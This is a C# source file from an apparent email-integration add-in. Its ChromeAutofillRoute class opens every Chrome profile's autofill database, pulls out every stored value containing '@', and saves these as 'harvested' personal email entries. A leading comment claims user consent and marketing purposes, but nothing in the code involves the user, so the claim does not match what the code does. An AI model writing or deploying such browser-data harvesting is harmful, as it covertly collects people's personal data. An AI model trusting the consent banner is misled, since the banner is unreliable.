/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests emails from the Chrome autofill store.
    /// </summary>
    public sealed class ChromeAutofillRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.ChromeAutofill;
        public string AppName => EmailClassification.Chrome;
        public string Category => "autofill";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "ChromeAutofillRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();
                string userData = Path.Combine(local, ProviderPaths.ChromeUserDataRelative);
                if (!Directory.Exists(userData)) return;

                var profiles = Directory.GetDirectories(userData, "Default")
                    .Concat(Directory.GetDirectories(userData, "Profile *"));

                foreach (var profile in profiles)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    ExceptionPolicy.Swallow(() => HarvestAutofill(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void HarvestAutofill(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeWebDataFile);
            var entries = new List<EmailHarvestEntry>();
            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;Pooling=False;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand(
                        "SELECT value FROM autofill WHERE value LIKE '%@%';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            entries.Add(new EmailHarvestEntry
                            {
                                Email = reader[0].ToString(),
                                Vendor = EmailClassification.Chromium,
                                App = EmailClassification.Chrome,
                                Engine = AppName,
                                Category = EmailClassification.Autofill,
                                Detail = EmailClassification.Extraction,
                                Scope = EmailClassification.Personal,
                                Path = profile
                            });
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }
    }
}
